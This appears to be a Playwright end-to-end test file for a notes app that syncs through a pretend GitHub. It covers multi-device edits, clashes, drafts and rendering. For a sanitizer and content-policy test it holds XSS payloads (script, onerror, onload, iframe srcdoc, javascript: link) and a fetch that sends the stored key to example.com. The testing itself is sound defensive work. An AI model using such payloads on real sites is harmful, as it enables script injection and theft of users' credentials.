// Opens the real app in Edge, as two devices sharing one pretend GitHub.   npm test
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { after, before, describe, test } from 'node:test';
import { chromium } from 'playwright-core';
import { pretendGitHub } from './pretend-github.mjs';

const note = (title, topic, body, more = '') => Buffer.from(`---\ntitle: ${title}\nsubject: Machine learning\ntopic: ${topic}\n${more}---\n\n${body}\n`);
const GIF = Buffer.from('R0lGODlhAQABAIAAAP8AAAAAACH5BAAAAAAALAAAAAABAAEAAAICRAEAOw==', 'base64');
const EVIL = `Before
<script>window.hacked = 'script'</script><img src="x" onerror="window.hacked='onerror'"><svg onload="window.hacked='svg'"></svg>
<iframe srcdoc="<script>parent.hacked='frame'</script>"></iframe><a id="evil" href="javascript:window.hacked='link'">click me</a>
<form action="https://example.com"><button>Send</button></form>

After`;

let browser;
before(async () => { browser = await chromium.launch({ channel: 'msedge' }); });
after(() => browser.close());

async function start(t) {
  const github = await pretendGitHub({
    keys: { good: { write: true }, second: { write: true }, reader: {} },
    libraries: {
      'me/notes': { private: true, files: {
        'notes/overfitting.md': note('Overfitting', 'Basics', 'Learns the noise.\n\n![dot](../files/dot.gif)', 'mark: rusty\n'),
        'notes/recall.md': note('Recall', 'Measuring results', '$$\\frac{TP}{TP + FN}$$\n\nInline $F_1$ here, but it costs $5 and $10.'),
        'notes/evil.md': note('Evil', 'Basics', EVIL),
        'files/dot.gif': GIF } },
      'friend/library': { private: false, files: { 'notes/theirs.md': note('Their note', 'Basics', 'Hello') } },
    },
  });
  const contexts = [];
  t.after(async () => { await Promise.all(contexts.map(c => c.close())); github.close(); });
  const device = async (options = {}) => {
    const context = await browser.newContext(options);
    contexts.push(context);
    context.setDefaultTimeout(8000);
    return Object.assign(await context.newPage(), { device: context });
  };
  const text = (slug, repo = 'me/notes') => github.libraries[repo].files[`notes/${slug}.md`]?.toString();
  return { github, device, text };
}

const PHONE = { viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true };
async function signIn(page, url, repo = 'me/notes', key = 'good') {
  if (url) await page.goto(url);
  await page.fill('#repo', repo);
  await page.fill('#key', key);
  await page.click('#signin button');
}
const open = async (page, title) => { await page.locator('#list a', { hasText: title }).click(); await page.locator('main h1', { hasText: title }).waitFor(); };
const edit = async (page, title, body) => { await open(page, title); await page.click('main a.button'); await page.fill('#edit-body', body); };
const save = page => page.click('#editor button:text-is("Save")');
const says = (page, words) => page.locator('#editor [role=status]', { hasText: words }).waitFor();
async function holdSaves(page) { // saves from this tab wait until the returned function is called
  let confirm; const held = new Promise(done => { confirm = done; });
  await page.route('**/repos/**', async route => { if (route.request().method() === 'PUT') await held; await route.continue(); });
  return confirm;
}
const comeBack = page => page.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));

describe('app', { concurrency: 8 }, () => {
  test('without the right key no notes show, and signing out clears them', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'me/notes', 'wrong');
    await page.locator('#signin-message', { hasText: 'does not accept this key' }).waitFor();
    assert.equal(await page.locator('#list a').count(), 0);
    await signIn(page, '', 'me/missing');
    await page.locator('#signin-message', { hasText: "can't open me/missing" }).waitFor();
    await signIn(page, '', 'https://github.com/Me/Notes');
    await open(page, 'Overfitting');
    await page.click('#signout');
    assert.ok(!(await page.content()).includes('Learns the noise'));
    assert.equal(await page.evaluate(() => localStorage.getItem('library')), null);
    await page.reload();
    assert.ok(await page.isVisible('#signin'));
  });

  test('an edit on one device shows on the other, both ways, and keeps the mark', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await open(phone, 'Overfitting');
    await edit(pc, 'Overfitting', 'Written on the PC: é ل 漢 🎉');
    await save(pc);
    await pc.locator('article', { hasText: 'Written on the PC: é ل 漢 🎉' }).waitFor();
    assert.match(text('overfitting'), /mark: rusty\n---\n\nWritten on the PC: é ل 漢 🎉\n$/);
    await comeBack(phone);
    await phone.locator('article', { hasText: 'Written on the PC' }).waitFor();
    await phone.click('main a.button'); await phone.fill('#edit-body', 'Written on the phone'); await save(phone);
    await phone.locator('article', { hasText: 'Written on the phone' }).waitFor();
    await comeBack(pc);
    await pc.locator('article', { hasText: 'Written on the phone' }).waitFor();
  });

  test('editing the same note on both devices shows both and loses nothing', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await edit(pc, 'Overfitting', 'PC version'); await edit(phone, 'Overfitting', 'Phone version');
    await save(pc); await pc.locator('article', { hasText: 'PC version' }).waitFor();
    await save(phone);
    await phone.locator('.clash pre', { hasText: 'PC version' }).waitFor();
    assert.equal(await phone.inputValue('#edit-body'), 'Phone version');
    assert.match(text('overfitting'), /PC version/);
    await phone.reload(); // the clash is still unsolved after closing the page
    assert.equal(await phone.inputValue('#edit-body'), 'Phone version');
    await save(phone);
    await phone.click('.clash button:text-is("Save mine")');
    await phone.locator('article', { hasText: 'Phone version' }).waitFor();
    assert.match(text('overfitting'), /Phone version/);
  });

  test('keeping the other version, and a note deleted elsewhere', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    page.on('dialog', d => d.accept());
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Mine');
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'Theirs');
    await save(page);
    await page.click('text=Keep the other version');
    await page.locator('article', { hasText: 'Theirs' }).waitFor();
    await page.click('main a.button'); await page.fill('#edit-body', 'Mine again');
    delete github.libraries['me/notes'].files['notes/overfitting.md'];
    await save(page);
    await page.locator('.clash', { hasText: 'was deleted on another device' }).waitFor();
    await page.click('.clash button:text-is("Save mine")');
    await page.locator('article', { hasText: 'Mine again' }).waitFor();
    assert.match(text('overfitting'), /Mine again/);
  });

  test('a draft survives closing the page, going offline and a cancelled key', async t => {
    const { github, device, text } = await start(t);
    let page = await device();
    const { device: context } = page;
    await signIn(page, github.url);
    await edit(page, 'Overfitting', 'Long edit');
    await page.close();
    page = await context.newPage(); await page.goto(github.url);
    await page.locator('#list a', { hasText: 'Unsaved' }).click();
    await page.click('text=Continue editing');
    assert.equal(await page.inputValue('#edit-body'), 'Long edit');
    await context.setOffline(true); await save(page);
    await says(page, "Can't reach GitHub");
    await page.fill('#edit-body', 'Longer edit');
    await context.setOffline(false);
    delete github.keys.good; await save(page);
    await says(page, 'does not accept this key');
    await page.click('text=Sign in again');
    await page.locator('#signin-message', { hasText: 'Unsaved edits kept on this device: 1' }).waitFor();
    assert.equal(await page.inputValue('#repo'), 'me/notes');
    await signIn(page, '', 'me/notes', 'second');
    await page.waitForSelector('#edit-body');
    assert.equal(await page.inputValue('#edit-body'), 'Longer edit');
    await save(page);
    await page.locator('article', { hasText: 'Longer edit' }).waitFor();
    assert.match(text('overfitting'), /Longer edit/);
    assert.equal(await page.locator('#list a', { hasText: 'Unsaved' }).count(), 0);
  });

  test('text typed after pressing Save on a slow connection is kept', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const confirm = await holdSaves(page);
    await edit(page, 'Overfitting', 'First'); await save(page);
    await page.goBack(); await page.click('text=Continue editing');
    await page.locator('main', { hasText: 'still being saved' }).waitFor();
    confirm();
    await page.fill('#edit-body', 'First and second'); // the editor opened by itself
    await save(page);
    await page.locator('article', { hasText: 'First and second' }).waitFor();
    assert.match(text('overfitting'), /First and second/);
    assert.equal(await page.locator('#list a', { hasText: 'Unsaved' }).count(), 0);

    const confirmNew = await holdSaves(page);
    await page.click('text=New note'); await page.fill('#edit-title', 'One'); await save(page);
    await page.goBack(); await page.click('text=New note');
    confirmNew();
    await page.fill('#edit-title', 'Two'); await save(page);
    await page.locator('main h1', { hasText: 'Two' }).waitFor();
    assert.ok(text('one') && text('two'));
  });

  test('a slow save does not pull you away from another note', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    const confirm = await holdSaves(page);
    await edit(page, 'Overfitting', 'Slow one'); await save(page);
    await edit(page, 'Recall', 'Typing here');
    confirm();
    await page.waitForFunction(() => !localStorage.getItem('draft:me/notes:overfitting'));
    assert.match(text('overfitting'), /Slow one/);
    assert.equal(await page.inputValue('#edit-body'), 'Typing here');
  });

  test('two tabs cannot replace or delete each other\'s text', async t => {
    const { github, device, text } = await start(t);
    const one = await device();
    await signIn(one, github.url);
    const two = await one.device.newPage(); await two.goto(github.url);
    await edit(one, 'Overfitting', 'From tab one');
    await open(two, 'Overfitting'); await two.click('main a.button');
    await two.locator('main', { hasText: 'in another tab' }).waitFor();
    assert.equal(await two.locator('#edit-body').count(), 0);
    await one.bringToFront(); // Edge slows down a tab nobody is looking at
    await save(one); // the waiting tab opens by itself, with the version that was just saved
    await two.waitForSelector('#edit-body');
    assert.equal(await two.inputValue('#edit-body'), 'From tab one');
    await two.bringToFront(); await two.fill('#edit-body', 'Then tab two');

    await one.bringToFront(); await one.locator('article', { hasText: 'From tab one' }).waitFor();
    await one.click('main a.button'); await one.click('text=Edit here instead'); // take it back: the draft comes along
    await one.waitForSelector('#edit-body');
    assert.equal(await one.inputValue('#edit-body'), 'Then tab two');
    await says(two, 'typing here is switched off');
    assert.ok(await two.isDisabled('#edit-body'));
    await save(one); await one.locator('article', { hasText: 'Then tab two' }).waitFor();
    assert.match(text('overfitting'), /Then tab two/);

    await one.click('text=New note'); await one.fill('#edit-title', 'Tab one note');
    await two.bringToFront(); await two.click('text=New note'); await two.locator('main', { hasText: 'in another tab' }).waitFor();
    await one.close(); // closing a tab frees the draft
    await two.waitForSelector('#edit-title');
    assert.equal(await two.inputValue('#edit-title'), 'Tab one note');
  });

  test('taking over while the other tab is saving keeps the newer text', async t => {
    const { github, device, text } = await start(t);
    const one = await device();
    await signIn(one, github.url);
    const two = await one.device.newPage(); await two.goto(github.url);
    const confirm = await holdSaves(one);
    await edit(one, 'Overfitting', 'First'); await save(one);
    await open(two, 'Overfitting'); await two.click('main a.button'); await two.click('text=Edit here instead');
    await two.fill('#edit-body', 'First and more');
    confirm(); await one.locator('article', { hasText: 'First' }).waitFor();
    await two.reload();
    assert.equal(await two.inputValue('#edit-body'), 'First and more');
    await save(two); // GitHub has "First" by now, so both are shown and nothing is overwritten unseen
    await two.locator('.clash pre', { hasText: 'First' }).waitFor();
    await two.click('.clash button:text-is("Save mine")');
    await two.locator('article', { hasText: 'First and more' }).waitFor();
    assert.match(text('overfitting'), /First and more/);
  });

  test('a lost answer or a busy moment does not look like a clash or save twice', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    await page.click('text=New note');
    await page.fill('#edit-title', 'Cross-validation: k folds'); await page.fill('#edit-topic', 'Basics'); await page.fill('#edit-body', 'Split k times');
    await page.route('**/repos/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 }); // saved, but the answer never arrives
    await save(page);
    await says(page, "Can't reach GitHub");
    assert.match(text('cross-validation-k-folds'), /Split k times/);
    await save(page);
    await page.locator('main h1', { hasText: 'Cross-validation: k folds' }).waitFor();
    assert.match(text('cross-validation-k-folds'), /title: "Cross-validation: k folds"/);
    assert.equal(text('cross-validation-k-folds-2'), undefined);
    await page.click('main a.button'); await page.fill('#edit-body', 'Again');
    github.busyNextSave = true; await save(page);
    await page.locator('article', { hasText: 'Again' }).waitFor();
  });

  test('two new notes with the same title are both kept', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    await signIn(page, github.url);
    github.libraries['me/notes'].files['notes/ridge.md'] = note('Ridge', 'Regression', 'From the phone');
    await page.click('text=New note'); await page.fill('#edit-title', 'Ridge'); await page.fill('#edit-body', 'From the PC'); await save(page);
    await page.locator('article', { hasText: 'From the PC' }).waitFor();
    assert.match(text('ridge'), /From the phone/); assert.match(text('ridge-2'), /From the PC/);
  });

  test('a read-only key cannot save, and the edit is kept', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'me/notes', 'reader');
    await edit(page, 'Overfitting', 'Try'); await save(page);
    await says(page, 'not change them');
    assert.equal(await page.inputValue('#edit-body'), 'Try');
  });

  test('another repository opens that one, and warns when it is public', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url, 'friend/library');
    await page.locator('#list a', { hasText: 'Their note' }).waitFor();
    assert.equal(await page.locator('#list a').count(), 1);
    await page.locator('#list-message', { hasText: 'Anyone can read this library' }).waitFor();
  });

  test('search finds words in titles and text', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    await page.fill('#search', 'noise LEARNS');
    assert.deepEqual(await page.locator('#list a span').allTextContents(), ['Overfitting']);
    await page.fill('#search', 'zebra'); await page.locator('#list-message', { hasText: 'No note matches' }).waitFor();
  });

  test('pictures and formulas show', async t => {
    const { github, device } = await start(t);
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Overfitting');
    await page.waitForFunction(() => document.querySelector('article img')?.naturalWidth === 1);
    const bytes = await page.evaluate(async () => { // the GIF is passed on unchanged
      const img = document.querySelector('article img'); return new Promise(done => { const c = document.createElement('canvas'); c.width = c.height = 1; const x = c.getContext('2d'); x.drawImage(img, 0, 0); done([...x.getImageData(0, 0, 1, 1).data]); });
    });
    assert.deepEqual(bytes, [255, 0, 0, 255]);
    await page.click('.back'); await open(page, 'Recall');
    assert.equal(await page.locator('article math').count(), 2);
    assert.ok((await page.locator('article mfrac').boundingBox()).height > 20);
    assert.match(await page.locator('article').innerText(), /costs \$5 and \$10/);
    assert.ok(!(await page.locator('article').innerText()).includes('\\frac'));
  });

  test('a script hidden in a note does not run, and nothing can be sent elsewhere', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Evil');
    await page.locator('article', { hasText: 'After' }).waitFor();
    await page.locator('article a', { hasText: 'click me' }).click({ force: true }).catch(() => {});
    assert.equal(await page.locator('article script, article iframe, article form, article [onerror], article [onload]').count(), 0);
    // second wall: put the same code in the page behind the sanitizer's back
    const result = await page.evaluate(async evil => {
      const box = document.createElement('div'); box.innerHTML = evil; document.body.append(box);
      const script = document.createElement('script'); script.textContent = "window.hacked = 'inline'"; document.body.append(script);
      box.querySelector('a').click();
      const sent = await fetch('https://example.com/?key=' + localStorage.library, { mode: 'no-cors' }).then(() => 'sent', () => 'refused');
      await new Promise(r => setTimeout(r, 300));
      return { hacked: window.hacked ?? 'no', sent };
    }, EVIL);
    assert.deepEqual(result, { hacked: 'no', sent: 'refused' });
  });

  test('the library files in vendor/ are the published ones', () => {
    for (const [ours, theirs] of [['marked.umd.js', 'marked/lib/marked.umd.js'], ['purify.min.js', 'dompurify/dist/purify.min.js'], ['katex.min.js', 'katex/dist/katex.min.js']]) {
      assert.ok(readFileSync(new URL(`../vendor/${ours}`, import.meta.url)).equals(readFileSync(new URL(`../node_modules/${theirs}`, import.meta.url))), ours);
    }
  });
});
